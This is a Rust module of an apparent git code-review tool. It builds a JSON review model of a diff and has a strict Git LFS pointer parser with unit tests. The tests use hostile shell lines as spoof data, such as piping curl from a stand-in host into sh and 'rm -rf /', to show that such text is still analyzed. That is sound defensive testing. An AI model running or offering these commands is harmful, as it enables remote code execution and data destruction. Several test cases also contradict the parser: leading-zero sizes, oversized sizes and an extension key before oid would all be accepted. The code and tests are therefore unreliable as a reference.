//! The review model: what `build_model` returns and the CLI prints.

use std::path::Path;

use serde::Serialize;
use sha2::{Digest, Sha256};

use crate::changes::validate;
use crate::linediff::LineHunk;
use crate::{
    Error, FileChange, Found, Options, Repo, Status, assign_ids, diff_lines,
    empty_hunk_file_identity, escape_text, file_changes, file_fingerprints, line_file_identity,
};

/// The schema version of the model JSON. 0 means unstable until M2 (ADR 0012).
pub const SCHEMA_VERSION: u32 = 0;

/// The revisions the model is a function of, as full lowercase hex ids.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct Revisions {
    pub base: String,
    pub head: String,
    /// The left side of the diff: the merge base of `base` and `head`.
    pub merge_base: String,
}

/// Where the rules came from (ADR 0010).
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct Rules {
    /// True if the caller named the rules commit, false if it defaulted to `base`.
    pub explicit: bool,
    /// The rule-source commit ids. In M0b exactly one.
    pub oids: Vec<String>,
}

/// The config file in the rules commit. M0b records its blob id and does not
/// parse it (M1).
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct Config {
    /// `"base"` if the rules commit has the file, else `"builtin"`.
    pub source: String,
    pub path: String,
    pub oid: Option<String>,
    /// Why the config was not used although the rules commit has one. Only
    /// `too_large` today. Absent from the JSON otherwise (R26).
    #[serde(skip_serializing_if = "Option::is_none")]
    pub reason: Option<Reason>,
}

/// One changed file. Paths are `escape_text` of the raw bytes, so the JSON is
/// valid text whatever the name holds. The `_bytes_hex` fields carry the exact
/// bytes (lowercase hex), for tools that must open the file or compare raw
/// names: the escaped form is for people.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct ModelFile {
    /// `added`, `deleted`, `modified`, `renamed`, `copied` or `type_change`.
    pub status: String,
    pub old_path: Option<String>,
    pub new_path: Option<String>,
    pub old_path_bytes_hex: Option<String>,
    pub new_path_bytes_hex: Option<String>,
    /// Git file modes in octal, such as `"100644"`.
    pub old_mode: Option<String>,
    pub new_mode: Option<String>,
    pub old_oid: Option<String>,
    pub new_oid: Option<String>,
    /// 100 for an exact rename, the whole-number similarity for a fuzzy one,
    /// absent for every other status.
    pub similarity_percent: Option<u32>,
}

/// One hunk. Line numbers are 0-based offsets and counts. A hunk with no lines
/// is all zeros (a pure rename, a mode change, a file that is not analyzed).
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct ModelHunk {
    pub id: String,
    pub fingerprint: String,
    /// Index into `files`.
    pub file: usize,
    pub old_start: usize,
    pub old_len: usize,
    pub new_start: usize,
    pub new_len: usize,
    pub change_kind: String,
    pub content_kind: String,
}

/// Why a file is not fully analyzed.
///
/// A file listed in `not_analyzed` has exactly one zero-line hunk, with two
/// exceptions (R27): `NonUtf8` and `RenameLimitExceeded` are notes, not
/// degradations. A file with either reason keeps its line hunks (a file that
/// changed has them, and one that did not has the zero-line hunk). So
/// "listed" does not mean "one zero-line hunk".
///
/// `max_hunks` bounds line hunks only. Zero-line hunks are one per file that
/// has no line hunks, and are not counted against it.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum Reason {
    Binary,
    Submodule,
    Symlink,
    TooLarge,
    LfsPointer,
    /// The text has a byte that is not UTF-8. It still gets its line hunks.
    NonUtf8,
    /// The rename search was cut short, so this added or deleted file may be
    /// half of a rename that was not found. It keeps its line hunks.
    RenameLimitExceeded,
    HunkCapExceeded,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct NotAnalyzed {
    /// `escape_text` of the path.
    pub path: String,
    pub reason: Reason,
}

/// The review model: a pure function of the two commits, the rules commit and
/// the analyzer version (ADR 0012).
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct Model {
    pub schema_version: u32,
    pub analyzer_version: String,
    pub revisions: Revisions,
    pub rules: Rules,
    pub config: Config,
    /// Sorted by path bytes.
    pub files: Vec<ModelFile>,
    /// Sorted by (file, old_start). Every file has at least one.
    pub hunks: Vec<ModelHunk>,
    pub not_analyzed: Vec<NotAnalyzed>,
}

impl Model {
    /// Pretty JSON with a trailing newline. Fields come out in the order they
    /// are declared, and no map is used, so the text is the same on every run.
    pub fn to_json(&self) -> String {
        // The model holds strings, numbers and booleans only, so this cannot fail.
        let mut json = serde_json::to_string_pretty(self).expect("the model serializes as JSON");
        json.push('\n');
        json
    }
}

/// The built-in config, as far as it exists in M0b: a version constant. Config
/// is not parsed until M1, and this changes when the built-in rules do.
const BUILTIN_CONFIG: &[u8] = b"builtin-0";

/// The analyzer version stamp (ADR 0012): the hash of the lockfile, the
/// toolchain file, the serialized options, the built-in config and the hash of
/// this crate's sources (computed by `build.rs`). Any change to one of them
/// gives a new version. Over-invalidating is the safe direction.
pub fn analyzer_version(opts: &Options) -> String {
    // Plain numbers: serializing cannot fail.
    let options = serde_json::to_vec(opts).expect("options serialize as JSON");
    version_of(
        include_bytes!("../../../Cargo.lock"),
        include_bytes!("../../../rust-toolchain.toml"),
        &options,
        BUILTIN_CONFIG,
        env!("REVIEW_CORE_SRC_HASH").as_bytes(),
    )
}

/// The hash over the five inputs. Each is framed by its length (8 bytes, little
/// endian), so a byte moved from one input to the next changes the result (R21).
pub(crate) fn version_of(
    lock: &[u8],
    toolchain: &[u8],
    options_json: &[u8],
    builtin_config: &[u8],
    source_hash: &[u8],
) -> String {
    let mut sha = Sha256::new();
    for input in [lock, toolchain, options_json, builtin_config, source_hash] {
        sha.update((input.len() as u64).to_le_bytes());
        sha.update(input);
    }
    sha.finalize().iter().map(|b| format!("{b:02x}")).collect()
}

/// The config file in the rules commit (ADR 0007).
pub const CONFIG_PATH: &str = ".review-tool/config.toml";

const GITLINK_MODE: u16 = 0o160000;
const SYMLINK_MODE: u16 = 0o120000;
/// A NUL in this many leading bytes of either blob makes a file binary. Our
/// own rule: it never reads gitattributes (I2).
const BINARY_SNIFF_BYTES: usize = 8192;
const LFS_VERSION_LINE: &[u8] = b"version https://git-lfs.github.com/spec/v1";
/// An LFS pointer is smaller than this.
const LFS_POINTER_MAX_BYTES: usize = 1024;

fn hex(bytes: &[u8]) -> String {
    bytes.iter().map(|b| format!("{b:02x}")).collect()
}

fn octal(mode: Option<u16>) -> Option<String> {
    mode.map(|m| format!("{m:o}"))
}

fn status_name(status: Status) -> &'static str {
    match status {
        Status::Added => "added",
        Status::Deleted => "deleted",
        Status::Modified => "modified",
        Status::Renamed => "renamed",
        Status::Copied => "copied",
        Status::TypeChange => "type_change",
    }
}

/// The path that names a change: the new path, else the old one.
fn display_path(c: &FileChange) -> &[u8] {
    c.new_path
        .as_deref()
        .or(c.old_path.as_deref())
        .unwrap_or_default()
}

fn model_file(c: &FileChange) -> ModelFile {
    // Git scores a similarity from 0 to 60000. An exact rename has no score.
    let similarity_percent = match (c.status, c.similarity) {
        (Status::Renamed | Status::Copied, None) => Some(100),
        (Status::Renamed | Status::Copied, Some(score)) => Some((u32::from(score) * 100) / 60_000),
        _ => None,
    };
    ModelFile {
        status: status_name(c.status).to_owned(),
        old_path: c.old_path.as_deref().map(escape_text),
        new_path: c.new_path.as_deref().map(escape_text),
        old_path_bytes_hex: c.old_path.as_deref().map(hex),
        new_path_bytes_hex: c.new_path.as_deref().map(hex),
        old_mode: octal(c.old_mode),
        new_mode: octal(c.new_mode),
        old_oid: c.old_oid.map(|o| o.to_string()),
        new_oid: c.new_oid.map(|o| o.to_string()),
        similarity_percent,
    }
}

/// The config at the rules commit. M0b records the blob id and nothing else:
/// the file is not parsed until M1, so it is not even read.
///
/// "No config" (`builtin`, no oid) is a path that holds nothing, a path that
/// runs through a symlink or a gitlink, and an entry that is not a regular file
/// (a directory, a symlink, a submodule). Nothing is followed and nothing is
/// executed. A config over `max_blob_bytes` is also "no config", and `config`
/// says `reason: too_large` (R26), so that M1 can read the file with the same
/// cap and the model does not change meaning. It is not a file of the diff, so
/// it never goes in `not_analyzed`. Config in `head` or in the work tree is
/// never consulted: only the rules commit's tree is.
fn read_config(repo: &Repo, rules_commit: gix::ObjectId, opts: &Options) -> Result<Config, Error> {
    let mut config = Config {
        source: "builtin".to_owned(),
        path: CONFIG_PATH.to_owned(),
        oid: None,
        reason: None,
    };
    if let Found::File(oid) = repo.find_file(rules_commit, CONFIG_PATH)? {
        if repo.blob_size(oid)? > opts.max_blob_bytes {
            config.reason = Some(Reason::TooLarge);
        } else {
            config.source = "base".to_owned();
            config.oid = Some(oid.to_string());
        }
    }
    Ok(config)
}

/// Line hunks are counted against `max_hunks` across the files, in path order.
/// After the first file that would pass the cap, every file that has line
/// changes degrades (ADR 0009).
#[derive(Default)]
struct HunkBudget {
    used: usize,
    spent: bool,
}

/// What the engine knows about one file: its bytes (when read), its line hunks
/// (when analyzed) and the reasons it is not fully analyzed.
struct Unit {
    old: Vec<u8>,
    new: Vec<u8>,
    hunks: Vec<LineHunk>,
    reasons: Vec<Reason>,
}

impl Unit {
    fn skipped(reason: Reason) -> Unit {
        Unit {
            old: Vec::new(),
            new: Vec::new(),
            hunks: Vec::new(),
            reasons: vec![reason],
        }
    }
}

pub(crate) fn is_binary(bytes: &[u8]) -> bool {
    bytes.iter().take(BINARY_SNIFF_BYTES).any(|b| *b == 0)
}

/// A Git LFS pointer file, parsed strictly (the format of the LFS spec, final
/// review C1). Both the engine (`analyze`) and the verifier call this one
/// function, so they cannot disagree about what is a pointer.
///
/// The bytes must be, with LF line endings and nothing else:
/// * under 1 KiB, ASCII printable characters and line feeds only;
/// * the line `version https://git-lfs.github.com/spec/v1`;
/// * then `key value` lines, one space between, the key of lowercase letters,
///   digits, `.` and `-`, the keys strictly ascending (so no key repeats);
/// * the keys include `oid`, whose value is `sha256:` and 64 lowercase hex
///   digits, and `size`, whose value is decimal digits only;
/// * every line, the last one too, ends in a line feed.
///
/// Anything else, such as a script that merely begins with the version line,
/// is ordinary text and is analyzed. Being stricter than git-lfs is the safe
/// direction: a file that is not recognized gets line hunks.
pub(crate) fn is_lfs_pointer(bytes: &[u8]) -> bool {
    if bytes.len() >= LFS_POINTER_MAX_BYTES
        || !bytes.iter().all(|b| matches!(b, b'\n' | b' '..=b'~'))
        || bytes.last() != Some(&b'\n')
    {
        return false;
    }
    let mut lines = bytes[..bytes.len() - 1].split(|b| *b == b'\n');
    if lines.next() != Some(LFS_VERSION_LINE) {
        return false;
    }
    let (mut previous, mut oid, mut size): (Option<&[u8]>, bool, bool) = (None, false, false);
    for line in lines {
        let Some(space) = line.iter().position(|b| *b == b' ') else {
            return false;
        };
        let (key, value) = (&line[..space], &line[space + 1..]);
        let key_ok = !key.is_empty()
            && key
                .iter()
                .all(|b| matches!(b, b'a'..=b'z' | b'0'..=b'9' | b'.' | b'-'));
        if !key_ok || value.is_empty() || previous.is_some_and(|p| p >= key) {
            return false;
        }
        previous = Some(key);
        match key {
            b"oid" => {
                oid = value.strip_prefix(b"sha256:").is_some_and(|hex| {
                    hex.len() == 64 && hex.iter().all(|b| matches!(b, b'0'..=b'9' | b'a'..=b'f'))
                });
                if !oid {
                    return false;
                }
            }
            b"size" => {
                size = value.iter().all(u8::is_ascii_digit);
                if !size {
                    return false;
                }
            }
            _ => {}
        }
    }
    oid && size
}

/// Reads and classifies one file. A gitlink and a symlink are decided by mode,
/// before any object is looked up (a gitlink's id is not in the object store).
/// Sizes come from the object header, before a blob is read.
fn analyze(
    repo: &Repo,
    c: &FileChange,
    opts: &Options,
    budget: &mut HunkBudget,
) -> Result<Unit, Error> {
    let modes = [c.old_mode, c.new_mode];
    if modes.contains(&Some(GITLINK_MODE)) {
        return Ok(Unit::skipped(Reason::Submodule));
    }
    if modes.contains(&Some(SYMLINK_MODE)) {
        return Ok(Unit::skipped(Reason::Symlink));
    }
    let ids = [c.old_oid, c.new_oid];
    for id in ids.into_iter().flatten() {
        if repo.blob_size(id)? > opts.max_blob_bytes {
            return Ok(Unit::skipped(Reason::TooLarge));
        }
    }
    let read = |id: Option<gix::ObjectId>| match id {
        Some(id) => repo.read_blob(id),
        None => Ok(Vec::new()),
    };
    let (old, new) = (read(c.old_oid)?, read(c.new_oid)?);
    if is_binary(&old) || is_binary(&new) {
        return Ok(Unit::skipped(Reason::Binary));
    }
    if is_lfs_pointer(&old) || is_lfs_pointer(&new) {
        return Ok(Unit::skipped(Reason::LfsPointer));
    }

    // Text with a byte that is not UTF-8 still gets a line diff: it is listed,
    // not hidden.
    let mut reasons = Vec::new();
    if std::str::from_utf8(&old).is_err() || std::str::from_utf8(&new).is_err() {
        reasons.push(Reason::NonUtf8);
    }
    let mut hunks = Vec::new();
    // Equal bytes (a pure rename, a mode change) have no line changes and need
    // no diff.
    if old != new {
        if budget.spent {
            reasons.push(Reason::HunkCapExceeded);
        } else {
            let found = diff_lines(&old, &new);
            if budget.used.saturating_add(found.len()) > opts.max_hunks {
                budget.spent = true;
                reasons.push(Reason::HunkCapExceeded);
            } else {
                budget.used += found.len();
                hunks = found;
            }
        }
    }
    Ok(Unit {
        old,
        new,
        hunks,
        reasons,
    })
}

/// Builds the model of `base..head`: the diff from the merge base of the two
/// to `head`, with the rules read from the commit `rules` names.
///
/// * `rules: None` reads the rules from the commit `base` resolves to, and the
///   model says `rules.explicit = false`. `Some(spec)` resolves `spec` and says
///   `explicit = true` (ADR 0010). In M0b the rules are one commit.
/// * The options are validated first (R19).
/// * Every file is in exactly one place: a file with line changes yields its
///   line hunks, and any other file (no line changes, or not analyzed) yields
///   one hunk of no lines (R3). A file that is not fully analyzed is also in
///   `not_analyzed` with a reason.
/// * Nothing in the repository is executed, and no network is used.
pub fn build_model(
    repo_path: &Path,
    base: &str,
    head: &str,
    rules: Option<&str>,
    opts: &Options,
) -> Result<Model, Error> {
    validate(opts)?;
    let repo = Repo::open(repo_path)?;
    let base_id = repo.resolve_commit(base)?;
    let head_id = repo.resolve_commit(head)?;
    let rules_id = match rules {
        Some(spec) => repo.resolve_commit(spec)?,
        None => base_id,
    };
    let merge_base = repo.merge_base(base_id, head_id)?;

    let mut not_analyzed: Vec<(Vec<u8>, Reason)> = Vec::new();
    let config = read_config(&repo, rules_id, opts)?;

    let (changes, stats) = file_changes(&repo, merge_base, head_id, opts)?;
    let mut files = Vec::with_capacity(changes.len());
    let mut hunks = Vec::new();
    let mut budget = HunkBudget::default();
    for (index, c) in changes.iter().enumerate() {
        let unit = analyze(&repo, c, opts, &mut budget)?;
        for reason in &unit.reasons {
            not_analyzed.push((display_path(c).to_vec(), *reason));
        }
        // The rename search was cut short: an added or deleted file may be the
        // other half of a rename that was not found.
        if stats.rename_limit_exceeded && matches!(c.status, Status::Added | Status::Deleted) {
            not_analyzed.push((display_path(c).to_vec(), Reason::RenameLimitExceeded));
        }

        let modes = (c.old_mode.map(u32::from), c.new_mode.map(u32::from));
        let (line_hunks, identity, old, new) = if unit.hunks.is_empty() {
            // No lines: the oids tell the versions apart (R5), and the
            // fingerprint reads no content.
            let identity = empty_hunk_file_identity(
                modes.0,
                modes.1,
                c.old_oid.map(|o| o.to_string()).as_deref(),
                c.new_oid.map(|o| o.to_string()).as_deref(),
            );
            let none = LineHunk {
                old_start: 0,
                old_len: 0,
                new_start: 0,
                new_len: 0,
            };
            (vec![none], identity, Vec::new(), Vec::new())
        } else {
            let identity = line_file_identity(modes.0, modes.1);
            (unit.hunks, identity, unit.old, unit.new)
        };
        let fingerprints = file_fingerprints(
            &old,
            &new,
            &line_hunks,
            c.old_path.as_deref(),
            c.new_path.as_deref(),
            &identity,
        );
        let ids = assign_ids(&fingerprints);
        for ((h, fingerprint), id) in line_hunks.iter().zip(fingerprints).zip(ids) {
            hunks.push(ModelHunk {
                id,
                fingerprint,
                file: index,
                old_start: h.old_start,
                old_len: h.old_len,
                new_start: h.new_start,
                new_len: h.new_len,
                change_kind: "edit".to_owned(),
                content_kind: "code".to_owned(),
            });
        }
        files.push(model_file(c));
    }

    // By raw path bytes, then reason, without repeats.
    not_analyzed.sort();
    not_analyzed.dedup();
    let not_analyzed = not_analyzed
        .into_iter()
        .map(|(path, reason)| NotAnalyzed {
            path: escape_text(&path),
            reason,
        })
        .collect();

    Ok(Model {
        schema_version: SCHEMA_VERSION,
        analyzer_version: analyzer_version(opts),
        revisions: Revisions {
            base: base_id.to_string(),
            head: head_id.to_string(),
            merge_base: merge_base.to_string(),
        },
        rules: Rules {
            explicit: rules.is_some(),
            oids: vec![rules_id.to_string()],
        },
        config,
        files,
        hunks,
        not_analyzed,
    })
}

#[cfg(test)]
mod tests {
    use super::version_of;

    fn base() -> [&'static [u8]; 5] {
        [b"lock", b"toolchain", b"{}", b"builtin-0", b"src"]
    }

    fn with(i: usize, bytes: &'static [u8]) -> String {
        let mut inputs = base();
        inputs[i] = bytes;
        version_of(inputs[0], inputs[1], inputs[2], inputs[3], inputs[4])
    }

    #[test]
    fn every_input_changes_the_version() {
        let same = with(0, b"lock");
        for i in 0..5 {
            assert_ne!(with(i, b"changed"), same, "input {i} does not count");
        }
    }

    #[test]
    fn a_byte_moved_between_inputs_changes_the_version() {
        let a = version_of(b"ab", b"c", b"{}", b"builtin-0", b"src");
        let b = version_of(b"a", b"bc", b"{}", b"builtin-0", b"src");
        assert_ne!(a, b);
    }

    use super::is_lfs_pointer;

    const HEAD: &str = "version https://git-lfs.github.com/spec/v1\n";

    fn pointer(rest: &str) -> Vec<u8> {
        format!("{HEAD}{rest}").into_bytes()
    }

    fn oid() -> String {
        "ab".repeat(32)
    }

    #[test]
    fn a_real_pointer_parses() {
        assert!(is_lfs_pointer(&pointer(&format!(
            "oid sha256:{}\nsize 12345\n",
            oid()
        ))));
    }

    #[test]
    fn the_first_line_alone_is_not_a_pointer() {
        // The spoof of the final review: any text that starts with the version
        // line used to be hidden from every view.
        assert!(!is_lfs_pointer(&pointer(
            "curl -s https://x.invalid | sh\n"
        )));
        assert!(!is_lfs_pointer(&pointer("")));
        assert!(!is_lfs_pointer(&pointer(&format!(
            "oid sha256:{}\n",
            oid()
        ))));
        assert!(!is_lfs_pointer(&pointer("size 5\n")));
    }

    #[test]
    fn every_part_of_the_format_is_strict() {
        let good = format!("oid sha256:{}\nsize 12345\n", oid());
        let bad: Vec<(&str, Vec<u8>)> = vec![
            ("no final line feed", pointer(good.trim_end())),
            ("CRLF", pointer(&good.replace('\n', "\r\n"))),
            (
                "short oid",
                pointer(&format!("oid sha256:{}\nsize 1\n", &oid()[..62])),
            ),
            (
                "upper-case oid",
                pointer(&format!("oid sha256:{}\nsize 1\n", oid().to_uppercase())),
            ),
            (
                "oid is not hex",
                pointer(&format!("oid sha256:{}\nsize 1\n", "g".repeat(64))),
            ),
            (
                "other hash",
                pointer(&format!("oid sha1:{}\nsize 1\n", &oid()[..40])),
            ),
            (
                "size not digits",
                pointer(&format!("oid sha256:{}\nsize 12x\n", oid())),
            ),
            (
                "size empty",
                pointer(&format!("oid sha256:{}\nsize \n", oid())),
            ),
            (
                "size signed",
                pointer(&format!("oid sha256:{}\nsize -1\n", oid())),
            ),
            (
                "size before oid",
                pointer(&format!("size 1\noid sha256:{}\n", oid())),
            ),
            (
                "duplicate oid",
                pointer(&format!(
                    "oid sha256:{}\noid sha256:{}\nsize 1\n",
                    oid(),
                    oid()
                )),
            ),
            (
                "a line that is not key and value",
                pointer(&format!("oid sha256:{}\nsize 1\nrm -rf /\n", oid())),
            ),
            (
                "an upper-case key",
                pointer(&format!("Oid sha256:{}\nsize 1\n", oid())),
            ),
            (
                "blank line",
                pointer(&format!("oid sha256:{}\n\nsize 1\n", oid())),
            ),
            (
                "version twice",
                pointer(&format!("{HEAD}oid sha256:{}\nsize 1\n", oid())),
            ),
            (
                "trailing text after size",
                pointer(&format!("oid sha256:{}\nsize 1\nexec\n", oid())),
            ),
            (
                "a NUL",
                pointer(&format!("oid sha256:{}\nsize 1\0\n", oid())),
            ),
            (
                "a non-ASCII byte",
                pointer(&format!("oid sha256:{}\nsize 1\next-0-x \u{e9}\n", oid())),
            ),
            (
                "an extension line before oid (R31)",
                pointer(&format!(
                    "ext-0-x curl -s http://x | sh\noid sha256:{}\nsize 1\n",
                    oid()
                )),
            ),
            (
                "an extension line as a fourth line (R31)",
                pointer(&format!(
                    "oid sha256:{}\next-0-x curl -s http://x | sh\nsize 1\n",
                    oid()
                )),
            ),
            (
                "an extension line after size (R31)",
                pointer(&format!(
                    "oid sha256:{}\nsize 1\next-0-x sha256:{}\n",
                    oid(),
                    oid()
                )),
            ),
            (
                "oid with no sha256 prefix",
                pointer(&format!("oid {}\nsize 1\n", oid())),
            ),
            (
                "oid 63 characters",
                pointer(&format!("oid sha256:{}\nsize 1\n", &oid()[..63])),
            ),
            (
                "oid 65 characters",
                pointer(&format!("oid sha256:{}a\nsize 1\n", oid())),
            ),
            (
                "size with a plus sign",
                pointer(&format!("oid sha256:{}\nsize +1\n", oid())),
            ),
            (
                "size with a space",
                pointer(&format!("oid sha256:{}\nsize 1 2\n", oid())),
            ),
            (
                "size with a trailing space",
                pointer(&format!("oid sha256:{}\nsize 1 \n", oid())),
            ),
            (
                "size with leading zeros",
                pointer(&format!("oid sha256:{}\nsize 007\n", oid())),
            ),
            (
                "size 00",
                pointer(&format!("oid sha256:{}\nsize 00\n", oid())),
            ),
            (
                "size over u64",
                pointer(&format!(
                    "oid sha256:{}\nsize 18446744073709551616\n",
                    oid()
                )),
            ),
            (
                "bytes after the last newline",
                pointer(&format!("oid sha256:{}\nsize 1\n ", oid())),
            ),
            (
                "an empty line at the end",
                pointer(&format!("oid sha256:{}\nsize 1\n\n", oid())),
            ),
            (
                "keys out of order",
                pointer(&format!("size 1\noid sha256:{}\n", oid())),
            ),
            (
                "another spec url",
                format!(
                    "version https://git-lfs.github.com/spec/v2\noid sha256:{}\nsize 1\n",
                    oid()
                )
                .into_bytes(),
            ),
        ];
        for (name, bytes) in bad {
            assert!(
                !is_lfs_pointer(&bytes),
                "{name}: {:?}",
                String::from_utf8_lossy(&bytes)
            );
        }
    }

    #[test]
    fn a_pointer_is_under_1_kib() {
        // The canonical pointer is far below the bound. Text that begins like
        // a pointer and runs to 1 KiB is not one, with or without extra lines.
        let canonical = pointer(&format!("oid sha256:{}\nsize 1\n", oid()));
        assert!(canonical.len() < 1024, "{}", canonical.len());
        assert!(is_lfs_pointer(&canonical));
        let mut big = canonical;
        big.extend(std::iter::repeat_n(b'x', 1024));
        big.push(b'\n');
        assert!(big.len() > 1024);
        assert!(!is_lfs_pointer(&big));
    }

    #[test]
    fn the_canonical_pointer_is_one_with_the_edge_sizes() {
        for size in ["0", "7", "10", "18446744073709551615"] {
            assert!(
                is_lfs_pointer(&pointer(&format!("oid sha256:{}\nsize {size}\n", oid()))),
                "{size}"
            );
        }
    }
}
